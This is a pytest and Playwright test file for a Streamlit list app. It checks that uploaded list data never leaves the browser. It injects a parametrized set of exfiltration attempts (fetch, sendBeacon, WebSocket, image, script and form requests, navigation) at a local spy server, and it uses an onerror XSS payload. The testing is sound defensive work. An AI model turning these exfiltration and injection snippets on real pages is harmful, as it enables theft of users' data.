"""Uses the real app in a real browser and checks that the list never leaves the page."""

import os
import socket
import subprocess
import sys
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from threading import Thread

import pytest

SECRET = "zqsecret"
LIST = f"- Milk {SECRET} ₹1,000\n- Onions 200\n- Netflix 199\n- {SECRET} thing 77123\n"


@pytest.fixture(scope="session")
def browser_type_launch_args(browser_type_launch_args):
    path = os.environ.get("CHROMIUM_PATH")  # to use a browser that is already installed
    return browser_type_launch_args | ({"executable_path": path} if path else {})


@pytest.fixture(scope="module")
def app():
    with socket.socket() as free:
        free.bind(("127.0.0.1", 0))
        port = free.getsockname()[1]
    url = f"http://127.0.0.1:{port}"
    options = ["--server.headless=true", f"--server.port={port}", "--server.address=127.0.0.1"]
    command = [sys.executable, "-m", "streamlit", "run", "streamlit_app.py", *options]
    server = subprocess.Popen(command)
    try:
        for _ in range(60):
            try:
                urllib.request.urlopen(f"{url}/_stcore/health", timeout=1)
                break
            except OSError:
                time.sleep(0.5)
        yield url
    finally:
        server.terminate()
        server.wait(10)


@pytest.fixture
def sent(page):
    """Everything the browser sends while the test runs."""
    traffic = []
    page.on("request", lambda request: traffic.append(f"{request.url} {request.post_data_buffer}"))
    page.on(
        "websocket",
        lambda socket: socket.on("framesent", lambda data: traffic.append(str(data))),
    )
    return traffic


@pytest.fixture
def inner(page, app, sent):
    page.goto(app)
    frame = page.frame_locator("iframe").frame_locator("iframe")
    frame.locator("#file").wait_for(state="attached", timeout=60_000)
    return frame


@pytest.fixture
def spy():
    """A website that notes every visit, to see what really gets out of the browser."""
    visits = []

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            visits.append(self.path)
            self.send_response(204)
            self.end_headers()

        do_POST = do_OPTIONS = do_GET

        def log_message(self, *_):
            pass

    with ThreadingHTTPServer(("127.0.0.1", 0), Handler) as server:
        Thread(target=server.serve_forever, daemon=True).start()
        yield f"http://127.0.0.1:{server.server_port}", visits
        server.shutdown()


def frame_of(page):
    return next(f for f in page.frames if f.parent_frame and f.parent_frame.parent_frame)


def test_using_a_list_sends_nothing(page, inner, sent):
    page.wait_for_timeout(1000)  # let the app finish loading
    assert any("_stcore" in item for item in sent)  # so we know the traffic is being recorded
    sent.clear()

    file = {"name": f"{SECRET}.md", "mimeType": "text/markdown", "buffer": LIST.encode()}
    inner.locator("#file").set_input_files(file)
    inner.locator("#mine").wait_for()
    assert inner.locator("#rows tr").count() == 4
    inner.locator("#rows input").nth(1).fill("900")
    inner.locator("#area").select_option("1")
    inner.locator("#rows button").first.click()
    inner.locator("#rows select").select_option(label="Curd, yogurt")
    assert "Curd, yogurt" in inner.locator("#rows tr").first.inner_text()
    page.wait_for_timeout(1500)

    assert not [item for item in sent if SECRET in item or "77123" in item]
    assert not [item for item in sent if not item.startswith(page.url)]
    saved = "[document.cookie, JSON.stringify(localStorage), JSON.stringify(sessionStorage)].join()"
    assert SECRET not in page.evaluate(saved)

    inner.locator("#clear").click()
    assert SECRET not in frame_of(page).content()


@pytest.mark.parametrize(
    "attempt",
    [
        "fetch(target)",
        "navigator.sendBeacon(target, 'x')",
        "new WebSocket(target.replace('http', 'ws'))",
        "document.body.append(Object.assign(new Image(), {src: target}))",
        "document.body.append(Object.assign(document.createElement('iframe'), {src: target}))",
        "document.head.append(Object.assign(document.createElement('script'), {src: target}))",
        "{const f = document.createElement('form'); f.action = target; document.body.append(f);"
        " f.submit()}",
        "location.href = target",
        "top.location.href = target",
        "window.open(target)",
        "parent.document.title",
        "localStorage.setItem('x', 'y')",
    ],
)
def test_the_page_cannot_send_even_if_it_tries(page, app, inner, spy, attempt):
    site, visits = spy
    page.evaluate("(url) => fetch(url, {mode: 'no-cors'})", f"{site}/control")
    assert visits == ["/control"]  # the spy does see what an ordinary page sends

    script = f"(target) => {{ try {{ {attempt}; return 'ran' }} catch (e) {{ return e.name }} }}"
    outcome = frame_of(page).evaluate(script, f"{site}/{SECRET}")
    page.wait_for_timeout(500)
    assert visits == ["/control"]
    assert page.url.rstrip("/") == app
    if "document.title" in attempt or "localStorage" in attempt:
        assert outcome == "SecurityError"


def test_text_in_the_list_is_never_run_as_code(page, inner):
    inner.locator("summary").click()
    inner.locator("#text").fill("<img src=x onerror=\"document.body.id='hacked'\"> 100\nMilk 50")
    inner.locator("#read").click()
    inner.locator("#mine").wait_for()
    assert inner.locator("#rows img").count() == 0
    assert inner.locator("body#hacked").count() == 0
